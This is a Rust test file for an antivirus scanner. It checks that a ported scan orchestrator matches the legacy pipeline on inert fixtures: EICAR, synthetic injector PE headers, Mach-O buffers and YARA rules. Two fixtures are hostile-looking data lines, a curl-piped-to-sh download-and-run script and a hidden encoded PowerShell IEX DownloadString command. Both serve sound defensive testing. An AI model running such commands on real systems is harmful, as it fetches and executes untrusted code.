//! Golden equivalence of the engine port (P010 E1): every fixture scanned
//! through the orchestrator gives the result the frozen pre-E1 pipeline
//! (`legacy_scan`) gives, apart from the documented E0-D1 change (after a
//! hash hit the other engines still run and add their findings).

#![allow(clippy::indexing_slicing, clippy::expect_used, clippy::unwrap_used, clippy::panic)]

use std::path::{Path, PathBuf};

use crate::config::ScanConfig;
use crate::engine::ScanEngine;
use crate::legacy_scan;
use crate::result::{Detection, DetectionType, EvidenceOrigin, ScanResult};

const EICAR: &[u8] = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

/// The slow regex shape of P008 design 2.1, inert (see the scanner tests).
const SLOW_RULE: &str =
    r"rule Slow_Release_Agent { strings: $r = /echo\s[^\n]{0,120}>\s*[^\s]*release_agent/ condition: $r }";

fn rule(name: &str, severity: Option<&str>, marker: &str) -> String {
    let meta = severity.map_or_else(String::new, |s| format!("meta: severity = \"{s}\""));
    format!("rule {name} {{ {meta} strings: $m = \"{marker}\" condition: $m }}\n")
}

fn levelled_rules() -> String {
    [
        rule("R_info", Some("info"), "MARK_INFO"),
        rule("R_low", Some("low"), "MARK_LOW"),
        rule("R_medium", Some("medium"), "MARK_MEDIUM"),
        rule("R_high", Some("high"), "MARK_HIGH"),
        rule("R_critical", Some("critical"), "MARK_CRITICAL"),
        rule("R_plain", None, "MARK_PLAIN"),
    ]
    .concat()
}

/// An engine whose YARA directory holds `files` (relative path, content).
fn engine_with_rules(files: &[(&str, String)], timeout_ms: Option<u64>) -> (tempfile::TempDir, ScanEngine) {
    let dir = tempfile::tempdir().expect("temp dir");
    let sig_dir = dir.path().join("signatures");
    let yara_dir = dir.path().join("yara");
    std::fs::create_dir_all(&sig_dir).expect("create sig dir");
    std::fs::create_dir_all(&yara_dir).expect("create yara dir");
    for (rel, content) in files {
        let path = yara_dir.join(rel);
        std::fs::create_dir_all(path.parent().expect("parent")).expect("create rule dir");
        std::fs::write(path, content).expect("write rule");
    }
    let mut config = ScanConfig::default()
        .with_signatures_dir(sig_dir)
        .with_yara_rules_dir(yara_dir)
        .with_quarantine_dir(dir.path().join("quarantine"));
    // The frozen pre-E1 `legacy_scan` pipeline never extracted archive members;
    // disable archive recursion here so this test verifies orchestrator parity.
    config.scan_archives = false;
    if let Some(ms) = timeout_ms {
        config = config.with_timeout(ms);
    }
    (dir, ScanEngine::new(config).expect("engine init"))
}

/// The repository's `signatures-db/` rule files, as fixtures and as the
/// on-disk rule set.
fn signatures_db_files() -> Vec<PathBuf> {
    let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../signatures-db");
    let mut files: Vec<PathBuf> = walkdir::WalkDir::new(root)
        .into_iter()
        .filter_map(Result::ok)
        .filter(|e| e.file_type().is_file())
        .map(walkdir::DirEntry::into_path)
        .collect();
    files.sort();
    files
}

fn high_entropy(size: usize) -> Vec<u8> {
    let mut state: u64 = 0xDEAD_BEEF_CAFE_1234;
    (0..size)
        .map(|_| {
            state ^= state << 13;
            state ^= state >> 7;
            state ^= state << 17;
            state.to_le_bytes()[0]
        })
        .collect()
}

/// A synthetic PE header with `apis` as strings and, if asked, a
/// high-entropy body (the shape of `tests/heuristic_detection.rs`).
fn suspicious_pe(apis: &[&str], entropy: bool) -> Vec<u8> {
    let mut pe = vec![0u8; 8192];
    let mut put = |at: usize, bytes: &[u8]| pe[at..at + bytes.len()].copy_from_slice(bytes);
    put(0, b"MZ");
    put(0x3C, &0x80u32.to_le_bytes());
    put(0x80, b"PE\x00\x00");
    put(0x84, &0x8664u16.to_le_bytes());
    put(0x86, &1u16.to_le_bytes());
    put(0x94, &0xF0u16.to_le_bytes());
    put(0x96, &0x22u16.to_le_bytes());
    put(0x98, &0x20Bu16.to_le_bytes());
    put(0x188, b".text\x00\x00\x00");
    put(0x1C4, &0xE000_0020u32.to_le_bytes());
    let mut off = 0x200;
    for api in apis {
        put(off, api.as_bytes());
        off += api.len() + 1;
    }
    if entropy {
        let noise = high_entropy(8000 - off);
        put(off, &noise);
    }
    pe
}

fn put_be32(b: &mut [u8], at: usize, v: u32) {
    b[at..at + 4].copy_from_slice(&v.to_be_bytes());
}

/// A fat Mach-O with `entries` architectures (the P010 F1 shape of the
/// scanner tests): one thin 64-bit arm64 `MH_EXECUTE` with no load commands,
/// then 64-byte junk slices, each slice at a 4 KiB boundary from
/// `first_offset` on. With 45 entries or more it is a Mach-O only by an entry
/// offset that points at the thin slice (`magic::detect_magic`), so with
/// `first_offset` at 0x10000 or past it the first 64 KiB alone do not show it.
pub fn fat_macho(entries: usize, first_offset: usize) -> Vec<u8> {
    assert!(first_offset >= 8 + 20 * entries, "slices overlap the table");
    let mut thin = vec![0u8; 256];
    thin[0..4].copy_from_slice(&0xFEED_FACFu32.to_le_bytes());
    thin[4..8].copy_from_slice(&0x0100_000Cu32.to_le_bytes());
    thin[12..16].copy_from_slice(&2u32.to_le_bytes());
    let junk = [0x55u8; 64];
    let mut b = vec![0u8; first_offset];
    put_be32(&mut b, 0, 0xCAFE_BABE);
    put_be32(&mut b, 4, u32::try_from(entries).expect("entry count"));
    for i in 0..entries {
        let slice: &[u8] = if i == 0 { &thin } else { &junk };
        let entry = 8 + 20 * i;
        let offset = b.len();
        put_be32(&mut b, entry, 0x0100_000C);
        put_be32(&mut b, entry + 8, u32::try_from(offset).expect("slice offset"));
        put_be32(&mut b, entry + 12, u32::try_from(slice.len()).expect("slice size"));
        b.extend_from_slice(slice);
        b.resize(b.len().next_multiple_of(0x1000), 0);
    }
    b
}

/// Every inert in-memory fixture, by name.
fn fixtures() -> Vec<(String, Vec<u8>)> {
    let injector = suspicious_pe(
        &["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "cmd.exe"],
        true,
    );
    let mut with_low = injector.clone();
    with_low.extend_from_slice(b" MARK_LOW ");
    let mut with_info = injector.clone();
    with_info.extend_from_slice(b" MARK_INFO ");
    let mut eicar_high = EICAR.to_vec();
    eicar_high.extend_from_slice(b"\nMARK_HIGH MARK_INFO\n");
    // The audit's MF-1 shape: 45 entries, of which one junk slice is empty
    // and one lies past the end of the file.
    let mut fat_45_junk = fat_macho(45, 0x1000);
    put_be32(&mut fat_45_junk, 8 + 20 + 12, 0);
    put_be32(&mut fat_45_junk, 8 + 40 + 8, 0x00FF_0000);
    let mut list: Vec<(String, Vec<u8>)> = vec![
        ("empty".into(), Vec::new()),
        ("plain".into(), b"This is a normal readme file with typical text content.".to_vec()),
        ("eicar".into(), EICAR.to_vec()),
        ("eicar_high".into(), eicar_high),
        ("entropy".into(), high_entropy(4096)),
        ("pe_injector".into(), injector),
        ("pe_quiet".into(), suspicious_pe(&["GetProcAddress"], false)),
        ("pe_injector_low".into(), with_low),
        ("pe_injector_info".into(), with_info),
        (
            "script".into(),
            b"#!/bin/sh\ncurl -s http://example.invalid/x | sh\nchmod +x /tmp/x\nnohup /tmp/x &\n".to_vec(),
        ),
        (
            "powershell".into(),
            b"powershell -nop -w hidden -enc SQBFAFgA IEX (New-Object Net.WebClient).DownloadString('x')".to_vec(),
        ),
        (
            "pdf_js".into(),
            b"%PDF-1.4\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n2 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj\n%%EOF".to_vec(),
        ),
        ("zip_header".into(), b"PK\x03\x04\x14\x00\x00\x00\x08\x00".to_vec()),
        ("elf_header".into(), b"\x7fELF\x02\x01\x01\x00".to_vec()),
        ("fat_macho_21".into(), fat_macho(21, 0x1000)),
        ("fat_macho_45_junk".into(), fat_45_junk),
        // Spot check MT-1: recognised as Mach-O only from the whole file.
        ("fat_macho_45_past_prefix".into(), fat_macho(45, 0x1_0000)),
        ("rule_text".into(), levelled_rules().into_bytes()),
    ];
    for marker in [
        "MARK_INFO",
        "MARK_LOW",
        "MARK_MEDIUM",
        "MARK_HIGH",
        "MARK_CRITICAL",
        "MARK_PLAIN",
    ] {
        list.push((marker.to_lowercase(), format!("payload {marker} end").into_bytes()));
    }
    list.push((
        "all_markers".into(),
        b"MARK_INFO MARK_LOW MARK_MEDIUM MARK_HIGH MARK_CRITICAL MARK_PLAIN".to_vec(),
    ));
    for path in signatures_db_files() {
        let name = path.display().to_string();
        list.push((name, std::fs::read(&path).expect("read fixture")));
    }
    list
}

/// `d` without the fields the port adds (engine, origin).
fn ported(d: &Detection) -> Detection {
    let mut d = d.clone();
    d.engine = None;
    d.origin = EvidenceOrigin::Host;
    d
}

/// Assert `new` (orchestrator) is equivalent to `old` (pre-E1) for `name`.
fn assert_equivalent(name: &str, old: &ScanResult, new: &ScanResult) {
    assert_eq!(new.threat_level, old.threat_level, "{name}: threat level\n{new:#?}");
    assert_eq!(new.threat_name, old.threat_name, "{name}: threat name\n{new:#?}");
    assert_eq!(new.detection_type, old.detection_type, "{name}: detection type");
    assert_eq!(new.report_only, old.report_only, "{name}: report only");
    let new_detections: Vec<Detection> = new.detections.iter().map(ported).collect();
    if old.detection_type == Some(DetectionType::Hash) {
        // E0-D1: the hash detection and detail lead; the other engines add
        // theirs after it.
        assert_eq!(new_detections.first(), old.detections.first(), "{name}: hash detection");
        assert_eq!(new.details.first(), old.details.first(), "{name}: hash detail");
        // A self-match the YARA layer now finds after the hash hit does not
        // make the result a signature source (P008 batch 2 design 4.7).
        assert_eq!(new.signature_source, old.signature_source, "{name}: signature source");
        return;
    }
    assert_eq!(new_detections, old.detections, "{name}: detections");
    assert_eq!(new.details, old.details, "{name}: details");
    assert_eq!(new.incomplete, old.incomplete, "{name}: incomplete");
    assert_eq!(new.signature_source, old.signature_source, "{name}: signature source");
    assert_eq!(
        new.self_match_rescans, old.self_match_rescans,
        "{name}: self-match rescans"
    );
}

/// Scan `data` both ways, from memory and from a file, and compare.
fn compare(engine: &ScanEngine, dir: &Path, name: &str, data: &[u8]) {
    let source = format!("fixture-{name}");
    let old = legacy_scan::scan_data(engine, data, Path::new(&source)).expect("legacy scan");
    let new = engine.scan_bytes(data, &source);
    assert_equivalent(name, &old, &new);
    assert_eq!(new.path, old.path, "{name}: path");

    let file = dir.join("fixture.bin");
    std::fs::write(&file, data).expect("write fixture");
    let old = legacy_scan::scan_data(engine, data, &file).expect("legacy scan");
    let new = engine.scan_file_sync(&file).expect("scan file");
    assert_equivalent(&format!("{name} (file)"), &old, &new);
    assert_eq!(new.path, old.path, "{name}: path (file)");
}

#[test]
fn engine_port_preserves_verdicts() {
    let mut rules: Vec<(&str, String)> = vec![("levels/levels.yar", levelled_rules())];
    let db_rules: Vec<(String, String)> = signatures_db_files()
        .into_iter()
        .filter(|p| p.extension().is_some_and(|e| e == "yar"))
        .map(|p| {
            let rel = p.file_name().expect("file name").to_string_lossy().into_owned();
            (format!("db/{rel}"), std::fs::read_to_string(&p).expect("read rule"))
        })
        .collect();
    rules.extend(db_rules.iter().map(|(rel, text)| (rel.as_str(), text.clone())));
    let (dir, engine) = engine_with_rules(&rules, None);

    // A hash hit, also on a buffer the YARA rules and the heuristics flag.
    let hash_plain = b"golden hash-hit payload".to_vec();
    let mut hash_marked = b"golden hash-hit MARK_HIGH MARK_INFO ".to_vec();
    hash_marked.extend_from_slice(EICAR);
    engine
        .signatures
        .as_database()
        .expect("database opened")
        .import_hashes(&[
            (
                prx_sd_signatures::hash::sha256_hash(&hash_plain),
                "Golden.Hash.Plain".to_string(),
            ),
            (
                prx_sd_signatures::hash::sha256_hash(&hash_marked),
                "Golden.Hash.Marked".to_string(),
            ),
        ])
        .expect("import hashes");

    let mut all = fixtures();
    all.push(("hash_plain".into(), hash_plain));
    all.push(("hash_marked".into(), hash_marked));
    assert!(all.len() > 30, "{} fixtures", all.len());
    for (name, data) in &all {
        compare(&engine, dir.path(), name, data);
    }
}

#[test]
fn engine_port_preserves_verdicts_at_the_yara_time_limit() {
    // P008 2b: a tier-2 timeout is Suspicious and incomplete on a clean
    // file, and leaves a built-in Malicious verdict standing.
    let (dir, engine) = engine_with_rules(&[("slow/slow.yar", SLOW_RULE.to_string())], Some(2000));
    let slow = b">release_agent".repeat(2 * 1024 * 1024 / 14);
    let mut eicar_slow = EICAR.to_vec();
    eicar_slow.extend_from_slice(&slow);
    compare(&engine, dir.path(), "slow", &slow);
    compare(&engine, dir.path(), "eicar_slow", &eicar_slow);
}

#[test]
fn engine_port_preserves_verdicts_without_disk_rules() {
    let (dir, engine) = engine_with_rules(&[], None);
    for (name, data) in fixtures() {
        compare(&engine, dir.path(), &name, &data);
    }
}

/// The corpus variant: every regular file under `PRX_SD_GOLDEN_DIR`, with
/// the rules under `PRX_SD_GOLDEN_YARA_DIR` when set. Run it in the gate
/// container on the inert 2,000-file set (P010 E1 batch note).
#[test]
#[ignore = "needs PRX_SD_GOLDEN_DIR (the inert golden corpus)"]
fn engine_port_preserves_verdicts_on_corpus() {
    let corpus = std::env::var_os("PRX_SD_GOLDEN_DIR").expect("PRX_SD_GOLDEN_DIR");
    let dir = tempfile::tempdir().expect("temp dir");
    let yara_dir = std::env::var_os("PRX_SD_GOLDEN_YARA_DIR").map_or_else(|| dir.path().join("yara"), PathBuf::from);
    std::fs::create_dir_all(&yara_dir).expect("create yara dir");
    let mut config = ScanConfig::default()
        .with_signatures_dir(dir.path().join("signatures"))
        .with_yara_rules_dir(yara_dir)
        .with_quarantine_dir(dir.path().join("quarantine"));
    config.scan_archives = false;
    let engine = ScanEngine::new(config).expect("engine init");
    let mut compared = 0usize;
    for entry in walkdir::WalkDir::new(corpus).into_iter().filter_map(Result::ok) {
        if !entry.file_type().is_file() {
            continue;
        }
        let path = entry.path();
        let Ok(data) = std::fs::read(path) else { continue };
        if data.len() as u64 > engine.config.max_file_size {
            continue;
        }
        let old = legacy_scan::scan_data(&engine, &data, path).expect("legacy scan");
        let new = engine.scan_file_sync(path).expect("scan file");
        assert_equivalent(&path.display().to_string(), &old, &new);
        compared += 1;
    }
    assert!(compared > 0, "no file compared");
}
